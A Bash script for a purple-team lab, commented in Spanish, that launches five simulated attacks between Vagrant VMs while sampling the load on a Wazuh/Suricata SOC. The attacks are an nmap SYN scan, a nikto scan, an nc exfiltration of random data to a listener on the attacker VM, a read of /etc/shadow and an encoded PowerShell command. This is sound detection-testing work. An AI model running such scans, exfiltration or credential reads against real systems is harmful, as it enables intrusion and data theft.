#!/usr/bin/env bash
# Task 28: ráfaga de 5 pruebas en paralelo con muestreo del SOC. Ejecutar
# desde lab/vagrant. Copia adaptada de evidencias/rendimiento/rafaga.sh
# (el original, histórico, no se modifica): añade la medición de reposo
# antes y el recuento de descartes después (Task 13 del plan de
# 2026-11-15, antes manuales).
set -u
OUT="$1"; mkdir -p "$OUT"
B64='VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAHQAZgBtAC0AYwBhAHIAZwBhACAAVAAtADAANgAnAA=='

# Reposo: CPU/memoria/cola de analysisd ANTES de la ráfaga.
(cd soc-kali-purple && vagrant ssh -c 'echo reposo; vmstat -w 1 2 | tail -1; free -m | sed -n 2p; sudo grep -E "^(events_received|events_dropped|event_queue_usage)" /var/ossec/var/run/wazuh-analysisd.state') > "$OUT/reposo.txt" 2>/dev/null

# Muestreo del SOC: 40 muestras de ~5 s (CPU, memoria, procesos, cola de analysisd)
(cd soc-kali-purple && vagrant ssh -c 'for i in $(seq 1 40); do echo "## $(date -u +%T)"; vmstat -w 1 2 | tail -1; free -m | sed -n 2p; ps -eo comm,%cpu,rss --sort=-%cpu | sed -n 2,6p; sudo grep -E "^(events_received|events_dropped|event_queue_usage)" /var/ossec/var/run/wazuh-analysisd.state | tr "\n" " "; echo; sleep 4; done' > "$OUT/soc-muestras.txt" 2>/dev/null) &
MON=$!
sleep 15

# Listener de exfiltración (T-13) en el atacante
(cd atacante-kali && vagrant ssh -c 'sudo systemd-run --unit=exfil-carga socat -u TCP-LISTEN:4444,reuseaddr OPEN:/dev/null' 2>/dev/null)
echo "inicio_rafaga $(date -u -Is)" > "$OUT/rafaga.txt"

(cd atacante-kali && vagrant ssh -c 'echo "T-01 t_attack $(date -u -Is)"; sudo nmap -n -sS -p- -T4 10.10.10.22 | tail -4; echo "T-01 fin $(date -u -Is)"' > "$OUT/t01.txt" 2>&1) &
sleep 3
(cd atacante-kali && vagrant ssh -c 'echo "T-02 t_attack $(date -u -Is)"; nikto -h http://10.10.10.22 -maxtime 120s 2>&1 | tail -4; echo "T-02 fin $(date -u -Is)"' > "$OUT/t02.txt" 2>&1) &
(cd victima-linux && vagrant ssh -c 'echo "T-13 t_attack $(date -u -Is)"; dd if=/dev/urandom bs=1M count=30 2>/dev/null | nc -N 10.10.10.100 4444; echo "rc=$? T-13 fin $(date -u -Is)"' > "$OUT/t13.txt" 2>&1) &
sleep 3
(cd victima-linux && vagrant ssh -c 'echo "T-10 t_attack $(date -u -Is)"; sudo cat /etc/shadow > /dev/null; echo "rc=$? T-10 fin $(date -u -Is)"' > "$OUT/t10.txt" 2>&1) &
(cd victima-windows && vagrant winrm -s powershell -c "\"T-06 t_attack \" + (Get-Date).ToUniversalTime().ToString(\"yyyy-MM-ddTHH:mm:ss.fff+00:00\"); powershell.exe -NoProfile -Command \"powershell.exe -NoProfile -EncodedCommand $B64\"; \"rc=\$LASTEXITCODE\"" 2>&1 | tr -d '\000' > "$OUT/t06.txt") &

wait $(jobs -p | grep -v "^$MON$")
echo "fin_rafaga $(date -u -Is)" >> "$OUT/rafaga.txt"
(cd atacante-kali && vagrant ssh -c 'sudo systemctl stop exfil-carga; systemctl is-active exfil-carga' 2>/dev/null) >> "$OUT/rafaga.txt"
wait $MON
echo "muestreo terminado $(date -u -Is)" >> "$OUT/rafaga.txt"

# Descartes: cola del logcollector y kernel_drops de Suricata DESPUÉS de la ráfaga.
(cd soc-kali-purple && vagrant ssh -c 'sudo grep -E "^(events_dropped|event_queue_usage)" /var/ossec/var/run/wazuh-analysisd.state; sudo grep -c "kernel_drops" /var/log/suricata/stats.log 2>/dev/null || true') > "$OUT/descartes.txt" 2>/dev/null
